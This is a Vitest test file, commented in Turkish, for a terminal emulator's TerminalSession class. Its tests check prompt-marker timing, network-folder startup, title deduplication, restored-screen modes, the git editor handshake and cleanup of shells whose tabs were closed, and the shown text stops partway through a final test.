// @vitest-environment jsdom
import type { ILink, ILinkProvider } from "@xterm/xterm";
import { describe, expect, it, vi } from "vitest";

import { api } from "../lib/ipc";
import { platform, setPlatform } from "../lib/platform";
import { useStore } from "../store/useStore";
import { TerminalSession } from "./TerminalSession";

/**
 * Kabuğun İLK çıktısı kaybolmamalı.
 *
 * ## Ölçülen belirti
 *
 * Yeni bir sekmede komut satırı hiç açılmıyor; sekmeyi yeniden başlatmak
 * düzeltiyor. Kutu yalnızca kabuk istemde beklerken açılıyor ve "istemde"
 * bilgisi kabuğun gönderdiği OSC 133;B işaretinden geliyor. O işaret KAÇARSA
 * bir daha gelmiyor — kabuk istemde sessizce bekliyor — ve kutu kalıcı olarak
 * kapalı kalıyor.
 *
 * ## Kök neden
 *
 * Rust tarafı PTY'yi doğurur doğurmaz okumaya başlıyor ve çıktıyı `app.emit`
 * ile yayımlıyor. Tauri'nin olay yayını TAMPONSUZ: o an kayıtlı dinleyici
 * yoksa veri düşüyor. Arayüz ise önce `ptySpawn` çağırıp SONRA dinleyiciyi
 * kuruyordu; ikisinin arasında en az bir IPC gidiş dönüşü var. Kabuğun ilk
 * istemi o aralığa denk gelince işaretler siliniyor.
 *
 * Yarış olduğu için belirti aralıklı: makine meşgulken (oturum geri
 * yüklenirken, on sekme birden açılırken) çok daha sık.
 *
 * ## Bu testin taklit ettiği şey
 *
 * `ptySpawn` taklidi, DÖNMEDEN ÖNCE ilk istemi yayımlıyor — gerçek sıra bu.
 * `emit` de Rust tarafı gibi davranıyor: dinleyici yoksa veriyi düşürüyor,
 * sessizce biriktirmiyor. Doğru sıra kurulmadıkça bu testler geçmiyor.
 */

const h = vi.hoisted(() => {
  const handlers = new Map<string, (bytes: Uint8Array) => void>();
  /**
   * `sessiz`: kabuk hiçbir entegrasyon işareti göndermiyor (sh gibi).
   * `entegre`: Rust betiği kabuğa verdi mi (`SpawnResult.integration`).
   */
  const durum = { sessiz: false, entegre: true };
  /** Her kabuğa verilen işaret anahtarı (`NTERMINAL_NONCE`), sekmeye göre. */
  const anahtar = new Map<string, string>();
  // Test dosyasındaki ESC/BEL sabitleri `vi.hoisted`dan SONRA tanımlanıyor.
  const isaret = new RegExp(
    `${String.fromCharCode(27)}\\](133|633|7);([^${String.fromCharCode(7)}${String.fromCharCode(27)}]*)${String.fromCharCode(7)}`,
    "g",
  );
  /** Yayımlanan her parça ve teslim edilip edilmediği. */
  const yayin: { id: string; teslim: boolean }[] = [];
  return {
    handlers,
    yayin,
    durum,
    anahtar,
    /**
     * KABUĞUN çıktısı: Rust tarafının `app.emit`i, dinleyici yoksa veri DÜŞER.
     *
     * İşaretler gerçek betiklerin yaptığı gibi sekmenin anahtarıyla bitiyor
     * (`133;A;<anahtar>`); testler diziyi anahtarsız yazıyor, ek burada.
     * Çıktının içine gömülü SAHTE işaret için `emitHam`.
     */
    emit(id: string, text: string) {
      const key = anahtar.get(id);
      const imzali = key
        ? text.replace(isaret, (_m, kod: string, yuk: string) =>
            `${String.fromCharCode(27)}]${kod};${yuk};${key}${String.fromCharCode(7)}`,
          )
        : text;
      this.emitHam(id, imzali);
    },
    /** Metni olduğu gibi yayımlar: anahtarı bilmeyen bir kaynağın çıktısı. */
    emitHam(id: string, text: string) {
      const handler = handlers.get(id);
      yayin.push({ id, teslim: !!handler });
      handler?.(new TextEncoder().encode(text));
    },
    reset() {
      handlers.clear();
      yayin.length = 0;
      h.olduruldu.length = 0;
      h.kapi = new Promise<void>((resolve) => {
        h.kapiyiAc = resolve;
      });
      durum.sessiz = false;
      durum.entegre = true;
      anahtar.clear();
      h.acilan.length = 0;
      h.acmaHatasi = false;
    },
    /** İşletim sisteminin tarayıcısında açılan adresler (`openExternal`). */
    acilan: [] as string[],
    /** `openExternal` başarısız olsun mu (tarayıcı açılamadı). */
    acmaHatasi: false,
    /** Kabuğa yazılan her şey (`ptyWrite`). */
    yazilan: [] as { id: string; data: string }[],
    /** `ptyKill` ile öldürülen kimlikler. */
    olduruldu: [] as string[],
    /** `ptyForeground`un bildirdiği program adı. */
    onPlan: null as string | null,
    /** `ptyForeground` bu kapı açılana kadar yanıt vermiyor. */
    onPlanKapi: Promise.resolve() as Promise<void>,
    /** `yavas-*` kimlikli spawn bu kapı açılana kadar dönmüyor. */
    kapi: Promise.resolve() as Promise<void>,
    kapiyiAc: (() => {}) as () => void,
    /** `dirExists`in yanıtı: ağ klasörü duruyor mu. */
    klasorVar: Promise.resolve(true) as Promise<boolean>,
  };
});

vi.mock("../lib/ipc", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  /** Kabuğun ilk istemi: istem başlıyor (A), istem bitti / girdi başlıyor (B). */
  const ilkIstem = `${ESC}]133;A${BEL}${ESC}]133;B${BEL}`;

  const ptySpawn = vi.fn(
    async (
      spec: { id: string; env?: Record<string, string> },
      onData: (bytes: Uint8Array) => void,
    ) => {
    // Kabuk anahtarı ortamından okuyor; betik verilmediyse (`entegre: false`)
    // anahtarı işaretlere ekleyecek kimse yok.
    const key = spec.env?.NTERMINAL_NONCE;
    if (key && h.durum.entegre) h.anahtar.set(spec.id, key);
    // Rust tarafının hata metni: profildeki kabuk bu makinede yok.
    if (spec.id.startsWith("dogmayan")) {
      throw new Error("kabuk baslatilamadi: C:\\Program Files\\PowerShell\\7\\pwsh.exe");
    }
    // Veri kanalı spawn'ın argümanı: Rust okumaya başladığında alıcı var.
    h.handlers.set(spec.id, onData);
    // Yavaş doğan kabuk: makine meşgulken spawn'ın yanıtı gecikiyor.
    if (spec.id.startsWith("yavas")) await h.kapi;
    // ÇIKTI SPAWN DÖNMEDEN yayımlanıyor: ConPTY okuyucusu Rust tarafında
    // süreç doğduğu anda başlıyor, komutun yanıtı arayüze varmadan önce.
    if (!h.durum.sessiz) h.emit(spec.id, ilkIstem);
    return {
      pid: 4242,
      shell: "powershell",
      integration: h.durum.entegre,
      cwd: "C:\\Users\\test",
    };
    },
  );

  const ptyWrite = vi.fn(async (id: string, data: string) => {
    h.yazilan.push({ id, data });
  });

  const ptyKill = vi.fn(async (id: string) => {
    h.olduruldu.push(id);
    return true;
  });

  /** Ön plandaki program (Rust `pty_foreground`); testler `h.onPlan`ı yazıyor. */
  const ptyForeground = vi.fn(async () => {
    await h.onPlanKapi;
    return { program: h.onPlan, readsKeys: true, echo: false };
  });

  const dirExists = vi.fn((_path: string) => h.klasorVar);

  /** İşletim sisteminin varsayılan tarayıcısı (Rust `open_external`). */
  const openExternal = vi.fn(async (url: string) => {
    if (h.acmaHatasi) throw new Error("tarayici acilamadi");
    h.acilan.push(url);
  });

  return {
    // Gerçek `api` yüzeyi geniş; testin ilgilendiği çağrılar `ptySpawn`,
    // `ptyWrite` ve `ptyKill`. Vekil, geri kalanını sessiz birer boş çağrıya
    // indiriyor — yüzey büyüdükçe testin bozulmaması için.
    api: new Proxy(
      { ptySpawn, ptyWrite, ptyKill, ptyForeground, dirExists, openExternal } as Record<string, unknown>,
      {
        get: (target, prop: string) =>
          target[prop] ?? vi.fn(async () => null),
      },
    ),
    onPtyExit: async () => () => {},
  };
});

function session(tabId: string) {
  return new TerminalSession({
    tabId,
    groupId: "g1",
    profileId: "p1",
    cwd: null,
    env: {},
    // Deponun açılış ayarları gerçek bir `Settings`: elle kurulan bir kopya
    // alanlar eklendikçe eskiyecekti.
    settings: useStore.getState().settings,
    windowsBuild: 22000,
    restoreScrollback: false,
  });
}

/** xterm yazmayı KUYRUĞA alıyor; ayrıştırma bittiğinde geri çağırıyor. */
function flush(s: TerminalSession): Promise<void> {
  return new Promise((resolve) => s.term.write("", () => resolve()));
}

describe("oturum başlangıcı", () => {
  it("kabuğun ilk isteminden gelen işaretler kaybolmuyor", async () => {
    h.reset();
    const s = session("t1");
    await s.start(null);
    await flush(s);

    expect(
      s.inputSignals().atPrompt,
      "ilk istem işareti kaçtı: komut kutusu bir daha açılmaz",
    ).toBe(true);
    void s.dispose(true);
  });

  it("dinleyici SPAWN'DAN ÖNCE kuruluyor", async () => {
    // Kök nedeni doğrudan adlandıran denetim: ilk parça teslim edilmeliydi.
    h.reset();
    const s = session("t2");
    await s.start(null);

    expect(h.yayin.length, "kabuk hiç yazmadı, taklit bozulmuş").toBeGreaterThan(0);
    expect(h.yayin[0].teslim, "ilk parça dinleyici yokken yayımlandı ve düştü").toBe(true);
    void s.dispose(true);
  });

  it("işaretler doğru sekmeye gidiyor", async () => {
    // Olay adı sekme kimliğinden türüyor; iki oturum birbirinin işaretini
    // görmemeli.
    h.reset();
    const a = session("t3");
    const b = session("t4");
    await a.start(null);
    await b.start(null);
    await flush(a);
    await flush(b);

    expect(a.inputSignals().atPrompt).toBe(true);
    expect(b.inputSignals().atPrompt).toBe(true);
    expect(h.yayin.map((y) => y.id)).toEqual(["t3", "t4"]);
    void a.dispose(true);
    void b.dispose(true);
  });
});

/**
 * Ağ klasöründeki sekme, sunucu yanıt vermiyorken.
 *
 * ÖLÇÜLDÜ (gerçek uygulama): kapalı sunucudaki klasörü sormak 42 sn sürüyor.
 * `pty_spawn` bunu ana iş parçacığında soruyordu ve pencere o süre boyunca
 * donuyordu. Soru artık önce arka planda soruluyor.
 */
describe("ağ klasöründe açılış", () => {
  const AG = "\\\\sunucu\\pay";

  /** `cwd`de açılan sekme; `yanitla` sunucunun geç gelen cevabı. */
  function acilan(tabId: string, cwd: string) {
    h.reset();
    vi.mocked(api.dirExists).mockClear();
    vi.mocked(api.ptySpawn).mockClear();
    let yanitla!: (exists: boolean) => void;
    h.klasorVar = new Promise((resolve) => {
      yanitla = resolve;
    });
    const s = session(tabId);
    s.cwd = cwd;
    const basladi = s.start(null);
    /** Kabuğa verilen klasör; kabuk doğmadıysa boş dizi. */
    const klasor = () => vi.mocked(api.ptySpawn).mock.calls.map(([spec]) => spec.cwd);
    return { s, basladi, yanitla, klasor };
  }

  it("sunucu yanıt verince kabuk o klasörde açılıyor, önce değil", async () => {
    const { s, basladi, yanitla, klasor } = acilan("ag1", AG);
    await vi.waitFor(() => expect(api.dirExists).toHaveBeenCalledWith(AG));
    expect(klasor(), "yanıt beklenmeden kabuk istendi: pencere donar").toEqual([]);
    yanitla(true);
    await basladi;
    expect(klasor()).toEqual([AG]);
    void s.dispose(true);
  });

  it("klasör yoksa kabuğa hiç verilmiyor", async () => {
    // Verilseydi Rust aynı klasörü ana iş parçacığında bir daha sorardı.
    const { s, basladi, yanitla, klasor } = acilan("ag2", AG);
    yanitla(false);
    await basladi;
    expect(klasor()).toEqual([null]);
    void s.dispose(true);
  });

  it("beklerken kapatılan sekme kabuk başlatmıyor", async () => {
    const { s, basladi, yanitla, klasor } = acilan("ag3", AG);
    await vi.waitFor(() => expect(api.dirExists).toHaveBeenCalled());
    void s.dispose(true);
    yanitla(true);
    await basladi;
    expect(klasor()).toEqual([]);
  });

  it("yerel klasör beklemiyor", async () => {
    const { s, basladi, klasor } = acilan("ag4", "C:\\proje");
    await basladi;
    expect(api.dirExists).not.toHaveBeenCalled();
    expect(klasor()).toEqual(["C:\\proje"]);
    void s.dispose(true);
  });
});

/**
 * "Kabuk başlatılıyor…" şeridi SONSUZA KADAR kalmamalı.
 *
 * BİLDİRİLEN HATA: başka bir bilgisayara kurulan uygulamada şerit hiç
 * kalkmadı. Şerit, depoda sinyal yokken ya da entegre bir kabuk henüz ilk
 * istemini bildirmemişken çiziliyor (bkz. `CommandInput`). İstem işareti hiç
 * gelmeyecekse oturum bunu depoya SÖYLEMEK zorunda; yoksa şerit yalan
 * söylemeye devam eder.
 *
 * Kök neden kabuk tarafındaydı (betik yürütme ilkesine takılıyordu, bkz.
 * pty.rs `POWERSHELL_BOOTSTRAP`). Bu testler aynı belirtinin öteki iki
 * kapısını kapatıyor: kabuğun hiç doğmaması ve betiğin yüklenememesi.
 */
describe("istem hiç gelmeyecekse", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);

  it("kabuk doğmadıysa depo duyuyor: sinyal ve çıkış", async () => {
    // Profilde bu makinede olmayan bir kabuk yolu (başka makineden içe
    // alınmış ayar). Eskiden yalnızca oturumun kendi bayrağı kalkıyordu; depo
    // hiçbir şey duymadığı için şerit sonsuza kadar "başlatılıyor" diyordu.
    h.reset();
    const s = session("dogmayan-1");
    const onInputSignals = vi.fn();
    const onExit = vi.fn();
    s.setCallbacks({ onInputSignals, onExit });
    await s.start(null);

    expect(onInputSignals, "depoya hiç sinyal gitmedi: şerit sonsuza kadar kalır").toHaveBeenCalled();
    expect(onInputSignals.mock.lastCall?.[0].integration).toBe(false);
    // Çıkış yolu: depo bir kez yeniden deniyor, olmazsa "kabuk açılamıyor"
    // kutusunu çiziyor (bkz. autoRestart.test.ts).
    expect(onExit).toHaveBeenCalledWith(null);
    void s.dispose(true);
  });

  it("betik yüklenemediyse oturum entegrasyonsuz sayılıyor", async () => {
    // Kabuk tarafı bunu `633;P;Integration=failed` ile bildiriyor.
    h.reset();
    const s = session("t7");
    const onInputSignals = vi.fn();
    s.setCallbacks({ onInputSignals });
    await s.start(null);
    await flush(s);
    expect(s.inputSignals().integration, "taklit bozulmuş").toBe(true);

    h.emit("t7", `${ESC}]633;P;Integration=failed${BEL}`);
    await flush(s);

    expect(s.inputSignals().integration).toBe(false);
    expect(s.integration, "durum çubuğu ve sekme noktası bunu okuyor").toBe(false);
    expect(onInputSignals.mock.lastCall?.[0].integration, "depo duymadı").toBe(false);
    void s.dispose(true);
  });
});

/**
 * Başlık bildirimi — DEĞİŞİM başına bir kez.
 *
 * Kabuklar başlığı çoğu zaman her istemde yeniden yazıyor (oh-my-zsh,
 * powerlevel10k ve starship `precmd`de kuruyor) ve xterm her OSC 0/2 için
 * olayı tetikliyor, metin aynı olsa bile.
 *
 * Korumasızken her istem `updateTab` → `set({groups})` zincirine çıkıyordu:
 * `map` yeni bir dizi ve yeni bir grup nesnesi ürettiği için `groups`un KİMLİĞİ
 * değişiyor ve `App` ile altındaki bütün ağaç yeniden çiziliyordu — ekranda
 * hiçbir şey değişmediği hâlde. Aynı koruma `updateCwd` içinde zaten vardı.
 */
describe("başlık bildirimi", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  const baslik = (text: string) => `${ESC}]0;${text}${BEL}`;

  async function kurulu(tabId: string) {
    h.reset();
    const s = session(tabId);
    const onTitle = vi.fn<(title: string) => void>();
    s.setCallbacks({ onTitle });
    await s.start(null);
    await flush(s);
    // Açılış sırasında bir başlık gelmiş olabilir; ölçüm bundan sonrası.
    onTitle.mockClear();
    return { s, onTitle };
  }

  it("aynı başlık ikinci kez bildirilmiyor", async () => {
    const { s, onTitle } = await kurulu("t5");

    h.emit("t5", baslik("~/projeler"));
    await flush(s);
    h.emit("t5", baslik("~/projeler"));
    await flush(s);

    expect(onTitle, "değişmeyen başlık depoya yazılıyor").toHaveBeenCalledTimes(1);
    expect(onTitle).toHaveBeenCalledWith("~/projeler");
    void s.dispose(true);
  });

  it("başlık gerçekten değişince bildiriliyor", async () => {
    // Korumanın bedeli olmamalı: sekme adı kabuğu izlemeye devam etsin.
    const { s, onTitle } = await kurulu("t6");

    h.emit("t6", baslik("~/projeler"));
    await flush(s);
    h.emit("t6", baslik("~/projeler/nterminal"));
    await flush(s);

    expect(onTitle.mock.calls.map((c) => c[0])).toEqual([
      "~/projeler",
      "~/projeler/nterminal",
    ]);
    expect(s.title).toBe("~/projeler/nterminal");
    void s.dispose(true);
  });
});

/**
 * Geri yüklenen ekran yeni kabuğu programın kiplerinde BIRAKMAMALI.
 *
 * BİLDİRİLEN: Claude Code tam ekran çalışırken uygulama yeniden başladı; geri
 * gelen sekmede komut kutusu yoktu, fareyi oynatmak isteme `^[[<35;12;1M`,
 * pencereye dönmek `^[[I` basıyordu. "Yeniden başlat" düzeltmiyordu. Kayıt
 * ikincil ekranı ve fare / odak kiplerini taşıyordu (diskteki dosyada
 * sayıldı: `?1049h`, `?1003h`, `?1004h`); gerekçe `RESTORE_RESET`te.
 */
describe("geri yüklenen ekran", () => {
  /** Düzeltmeden önceki `serialize` çıktısının biçimi: ana ekran, ikincil ekran, kipler. */
  const ESKI_KAYIT =
    "onceki komutun ciktisi\r\n" +
    "\x1b[?1049h\x1b[H" +
    "programin son karesi" +
    "\x1b[?1h\x1b[?2004h\x1b[?1004h\x1b[?1003h\x1b[?1006h\x1b[?25l";

  it("eski kayıttan sonra kabuk ana ekranda ve varsayılan kiplerde başlıyor", async () => {
    const s = session("geri-eski");
    await s.start(ESKI_KAYIT);
    await flush(s);

    expect(s.term.buffer.active.type, "kabuk ikincil ekranda doğdu").toBe("normal");
    expect(s.term.modes.mouseTrackingMode, "fare hareketleri kabuğa yazılır").toBe("none");
    expect(s.term.modes.sendFocusMode, "odak değişimi kabuğa yazılır").toBe(false);
    expect(s.term.modes.applicationCursorKeysMode).toBe(false);
    expect(s.term.modes.bracketedPasteMode).toBe(false);

    // Kutunun açılması için gereken: istemde ve ikincil ekranda değil.
    expect(s.inputSignals()).toMatchObject({ atPrompt: true, altScreen: false });

    // Ana ekrandaki çıktı yerinde; ikincil ekranın karesi değil.
    const satirlar = Array.from({ length: s.term.buffer.active.length }, (_, i) =>
      s.term.buffer.active.getLine(i)?.translateToString(true),
    ).join("\n");
    expect(satirlar).toContain("onceki komutun ciktisi");
    expect(satirlar).not.toContain("programin son karesi");

    // `?1004h` yazıldığı anda xterm odağı bildiriyor; o rapor kabuğa gitmemeli.
    const raporlar = h.yazilan
      .filter((w) => w.id === "geri-eski")
      .filter((w) => w.data.includes("\x1b[I") || w.data.includes("\x1b[O"));
    expect(raporlar, "geri yükleme sırasında üretilen odak raporu kabuğa gitti").toEqual([]);
    void s.dispose(true);
  });

  it("kayıt ikincil ekranı ve kipleri içermiyor", async () => {
    const s = session("geri-kayit");
    await s.start(null);
    s.term.write("normal satir\r\n" + "\x1b[?1049h" + "tam ekran" + "\x1b[?1003h\x1b[?1004h\x1b[?1h");
    await flush(s);

    const kayit = s.serialize();
    expect(kayit).toContain("normal satir");
    for (const parca of ["\x1b[?1049h", "tam ekran", "\x1b[?1003h", "\x1b[?1004h", "\x1b[?1h"]) {
      expect(kayit, JSON.stringify(parca)).not.toContain(parca);
    }
    void s.dispose(true);
  });
});

/**
 * İkincil ekrana geçişte ve dönüşte blok katmanı tazeleniyor.
 *
 * Katman ikincil ekranda hiçbir şey çizmiyor (gerekçe `TerminalBlocks`ta:
 * "Önceki oturum burada bitti" şeridi tam ekran programın ortasında sabit
 * kalıyordu). Bu ancak geçiş anında bir çizim olursa işe yarıyor; olmazsa
 * eski çizim programın ekranında, dönüşte de eksik çizim ana ekranda kalır.
 * Tazelemeyi xterm'in tampon değişiminde yaydığı kaydırma olayı getiriyor.
 */
describe("ikincil ekran ve blok katmanı", () => {
  const kare = () => new Promise<void>((resolve) => requestAnimationFrame(() => resolve()));

  it("geçişte ve dönüşte katman tazeleniyor, ayıraç yerinde kalıyor", async () => {
    const s = session("alt-katman");
    await s.start("onceki oturumun ciktisi\r\n");
    await flush(s);
    const satir = s.restoreDividerLine();
    expect(satir, "geri yüklemede ayıraç kurulmadı").not.toBe(null);

    const cizim = vi.fn();
    s.setBlockListener(cizim);

    s.term.write("\x1b[?1049h" + "tam ekran program");
    await flush(s);
    await kare();
    expect(s.altScreenActive()).toBe(true);
    expect(cizim, "ikincil ekrana geçişte katman tazelenmedi").toHaveBeenCalled();

    cizim.mockClear();
    s.term.write("\x1b[?1049l");
    await flush(s);
    await kare();
    expect(s.altScreenActive()).toBe(false);
    expect(cizim, "ana ekrana dönüşte katman tazelenmedi").toHaveBeenCalled();
    expect(s.restoreDividerLine(), "ayıraç ikincil ekrandan sonra yerini kaybetti").toBe(satir);
    void s.dispose(true);
  });
});

/**
 * git'in mesaj isteği (`nterminal-edit.sh`, OSC 633;P;EditFile).
 *
 * Betik önce bir ONAY satırı bekliyor (2 sn; gelmezse uygulama özelliği
 * bilmiyor sayılıp `vi` açılıyor), sonra sonucu. Kutu açılamıyorsa yanıt
 * `editor`. Satır sonu `\n`: betik kanonik kipte okuyor.
 */
describe("git mesaj isteği", () => {
  const ISTEK = "\x1b]633;P;EditFile=/repo/.git/MERGE_MSG\x07";
  const yazilan = () => h.yazilan.map((w) => w.data);

  it("onay yazılıyor, kutuya bildiriliyor; sonuç bir kez gidiyor", async () => {
    const s = session("duzenle");
    const istekler: (string | null)[] = [];
    s.setCallbacks({ onEditRequest: (yol) => istekler.push(yol) });
    await s.start(null);
    await flush(s);
    h.yazilan.length = 0;

    h.emit("duzenle", ISTEK);
    await flush(s);
    expect(yazilan()).toEqual(["ack\n"]);
    expect(istekler).toEqual(["/repo/.git/MERGE_MSG"]);
    expect(s.editRequest()).toBe("/repo/.git/MERGE_MSG");

    s.finishEdit("ok");
    // Çift tıklama: ikinci yanıt bir sonraki komutun satırına düşerdi.
    s.finishEdit("ok");
    expect(yazilan()).toEqual(["ack\n", "ok\n"]);
    expect(istekler).toEqual(["/repo/.git/MERGE_MSG", null]);
    expect(s.editRequest()).toBe(null);
    void s.dispose(true);
  });

  it("komut biterse istek düşüyor: git'e yanıt verecek kimse kalmadı", async () => {
    const s = session("duzenle-biter");
    const istekler: (string | null)[] = [];
    s.setCallbacks({ onEditRequest: (yol) => istekler.push(yol) });
    await s.start(null);
    await flush(s);
    h.emit("duzenle-biter", ISTEK);
    await flush(s);
    h.emit("duzenle-biter", "\x1b]133;D;130\x07");
    await flush(s);
    expect(istekler).toEqual(["/repo/.git/MERGE_MSG", null]);
    expect(s.editRequest()).toBe(null);
    void s.dispose(true);
  });

  it("ayar kapalıysa betik git'in kendi düzenleyicisine yönlendiriliyor", async () => {
    // Ayar sonradan kapatılsa da açık sekmelerin betiği sormaya devam ediyor;
    // yanıt onları eski yola döndürüyor.
    const once = useStore.getState().settings;
    useStore.setState({ settings: { ...once, behavior: { ...once.behavior, gitEditorInBox: false } } });
    try {
      const s = session("duzenle-kapali");
      const istekler: (string | null)[] = [];
      s.setCallbacks({ onEditRequest: (yol) => istekler.push(yol) });
      await s.start(null);
      await flush(s);
      h.yazilan.length = 0;
      h.emit("duzenle-kapali", ISTEK);
      await flush(s);
      expect(yazilan()).toEqual(["editor\n"]);
      expect(istekler).toEqual([]);
      void s.dispose(true);
    } finally {
      useStore.setState({ settings: once });
    }
  });
});

/**
 * Tam ekrandaki programın adı: tuş çubuğu (`KeyBar`) onu gösteriyor.
 *
 * Ad ekrana girer girmez soruluyor; ekrandan çıkınca sinyal sıfırlanıyor —
 * yoksa bir sonraki tam ekran programda bir an eski programın düğmeleri
 * (vim'in `:q!`'i less'e) görünürdü.
 */
describe("tam ekrandaki program", () => {
  it("ikincil ekrana girince soruluyor, çıkınca sıfırlanıyor", async () => {
    const s = session("on-plan");
    const sinyaller: { program: string | null }[] = [];
    s.setCallbacks({ onInputSignals: (sig) => sinyaller.push(sig) });
    await s.start(null);
    await flush(s);

    h.onPlan = "vim";
    s.term.write("\x1b[?1049h");
    await flush(s);
    // Sorgunun yanıtı bir mikro görev sonra geliyor.
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(s.inputSignals().program).toBe("vim");
    expect(sinyaller.at(-1)?.program, "değişim bildirilmedi").toBe("vim");

    s.term.write("\x1b[?1049l");
    await flush(s);
    expect(s.inputSignals().program, "ana ekranda program adı kaldı").toBe(null);
    expect(sinyaller.at(-1)?.program).toBe(null);

    // İkinci tam ekran program: yanıt gelene kadar ad YOK, eski ad değil.
    let ac!: () => void;
    h.onPlanKapi = new Promise<void>((resolve) => (ac = resolve));
    h.onPlan = "less";
    s.term.write("\x1b[?1049h");
    await flush(s);
    expect(s.inputSignals().program, "önceki programın adı kaldı").toBe(null);
    ac();
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(s.inputSignals().program).toBe("less");

    h.onPlan = null;
    h.onPlanKapi = Promise.resolve();
    void s.dispose(true);
  });
});

/**
 * Kapanan sekme için kabuk DOĞMAMALI; doğduysa ÖLDÜRÜLMELİ.
 *
 * `start` üç kez bekliyor (iki dinleyici kaydı, bir `ptySpawn`) ve bu
 * aralıkta `dispose` çalışabiliyor: çalışma alanı geri yüklenirken sekmeyi
 * hemen kapatmak, "Kabuk başlatılıyor…" şeridi dururken "Kabuğu yeniden
 * başlat". Bayrak yokken `start` kaldığı yerden devam ediyordu: dinleyiciler
 * artık kimsenin okumadığı listeye giriyor (kalıcı sızıntı), kabuk ölü sekme
 * için doğuyor ve onu `kill_all` dışında kimse öldürmüyordu.
 */
describe("spawn sürerken kapatılan sekme", () => {
  /** Mikro görevleri boşaltır: `start` bir sonraki `await`ine kadar ilerler. */
  const bosalt = () => new Promise<void>((resolve) => setTimeout(resolve, 0));

  it("dinleyiciler kurulurken kapatıldı: spawn hiç çağrılmıyor", async () => {
    h.reset();
    const { api } = await import("../lib/ipc");
    const spawnSayisi = vi.mocked(api.ptySpawn).mock.calls.length;
    const s = session("yavas-erken");
    const basladi = s.start(null);
    // İlk `await`te: dinleyici kaydı daha listeye girmedi.
    await s.dispose(true);
    h.kapiyiAc();
    await basladi;

    expect(vi.mocked(api.ptySpawn).mock.calls.length, "ölü sekme için kabuk doğdu").toBe(spawnSayisi);
    expect(h.handlers.has("yavas-erken"), "spawn çağrılmadı, kanal da kurulmamalı").toBe(false);
  });

  it("spawn beklenirken kapatıldı: geç doğan kabuk öldürülüyor", async () => {
    h.reset();
    const s = session("yavas-gec");
    const basladi = s.start(null);
    await bosalt();
    // `start` şu an `ptySpawn`ı bekliyor; dinleyiciler kurulu.
    expect(h.handlers.has("yavas-gec"), "taklit bozulmuş: spawn'a ulaşılmadı").toBe(true);

    await s.dispose(true);
    const dispozdaOldurme = h.olduruldu.filter((id) => id === "yavas-gec").length;

    h.kapiyiAc();
    await basladi;
    await bosalt();
    // Kanal kabuk ölene kadar canlı kalabilir; gelen veri dispose edilmiş
    // xterm'e yazılmamalı (bayrak veri geri çağrısında da denetleniyor).
    expect(() => h.emit("yavas-gec", "gec gelen cikti")).not.toThrow();

    // `dispose`un `ptyKill`i PTY yokken gitti ve boşa düştü; kabuk doğunca
    // `start` kendisi öldürmeli.
    expect(
      h.olduruldu.filter((id) => id === "yavas-gec").length,
      "geç doğan kabuk sahipsiz kaldı",
    ).toBe(dispozdaOldurme + 1);
    expect(s.pid, "kapanmış oturum doğan kabuğu benimsedi").toBeNull();
  });
});

/**
 * Kabuk entegrasyonunun İDDİASI ile KANITI ayrı şeyler.
 *
 * ÖLÇÜLEN HATA (kullanıcı ekran görüntüsüyle bildirdi): `/bin/sh` profilinde
 * kabuk istemde bekliyorken alt çubukta "Komut çalışıyor…" ve Durdur düğmesi
 * sonsuza kadar duruyordu; komut kutusu hiç açılmıyordu. Sebep: `--init-file`i
 * yok sayan `sh` hiçbir OSC 133 işareti göndermiyor, arayüz ise entegrasyonu
 * Rust'ın iddiasına (`SpawnResult.integration`) bakıp var sayıyordu.
 *
 * Kök neden ayrıca giderildi (Rust: `sh` için `ENV`); bu testler GENEL güvenlik
 * ağını bağlıyor: iddia kanıtlanmazsa geri çekiliyor, sekme düz terminal gibi
 * davranıyor.
 */
describe("entegrasyon kanıtı", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  const isaretler = `${ESC}]133;A${BEL}${ESC}]133;B${BEL}`;

  it("işaret zamanında gelirse iddia hiç düşmüyor", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      h.reset();
      const s = session("ik1");
      await s.start(null);
      await vi.advanceTimersByTimeAsync(50); // xterm yazmayı işlesin
      expect(s.inputSignals().integration).toBe(true);
      await vi.advanceTimersByTimeAsync(30_000);
      expect(s.inputSignals().integration, "kanıtlanmış iddia geri çekildi").toBe(true);
      void s.dispose(true);
    } finally {
      vi.useRealTimers();
    }
  });

  it("işaret hiç gelmezse iddia geri çekiliyor (sh gibi)", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      h.reset();
      h.durum.sessiz = true;
      const s = session("ik2");
      const sinyal = vi.fn();
      s.setCallbacks({ onInputSignals: sinyal });
      await s.start(null);
      // Başlangıçta iddia geçerli: kabuk henüz açılıyor olabilir.
      expect(s.inputSignals().integration).toBe(true);

      await vi.advanceTimersByTimeAsync(6_000);
      expect(s.inputSignals().integration, "kanıtsız iddia sonsuza kadar sürdü").toBe(false);
      // Arayüz bunu ÖĞRENMELİ: yalnızca alanı değiştirmek yetmez.
      expect(sinyal).toHaveBeenLastCalledWith(
        expect.objectContaining({ integration: false }),
      );
      void s.dispose(true);
    } finally {
      vi.useRealTimers();
    }
  });

  it("geç gelen işaret iddiayı GERİ AÇIYOR", async () => {
    // Ağır bir .zshrc'li kabuk 5 sn'den sonra da isteme gelebilir; o zaman
    // komut kutusu açılmalı, sekme sonsuza kadar düz terminal kalmamalı.
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      h.reset();
      h.durum.sessiz = true;
      const s = session("ik3");
      await s.start(null);
      await vi.advanceTimersByTimeAsync(6_000);
      expect(s.inputSignals().integration).toBe(false);

      h.emit("ik3", isaretler);
      await vi.advanceTimersByTimeAsync(50);
      expect(s.inputSignals().integration, "geç işaret iddiayı geri açmadı").toBe(true);
      expect(s.inputSignals().atPrompt).toBe(true);
      void s.dispose(true);
    } finally {
      vi.useRealTimers();
    }
  });

  it("Rust'ın iddia etmediği kabukta işaret gelse bile entegrasyon açılmıyor", async () => {
    // Entegrasyonu KAPALI profil (Özel profil, kullanıcı kapattı): bir iç kabuk
    // ya da çıktıdaki rastgele bir OSC 133 kimlik kazandırmamalı — o sekmede
    // komut kutusu hiç açılmamalı.
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
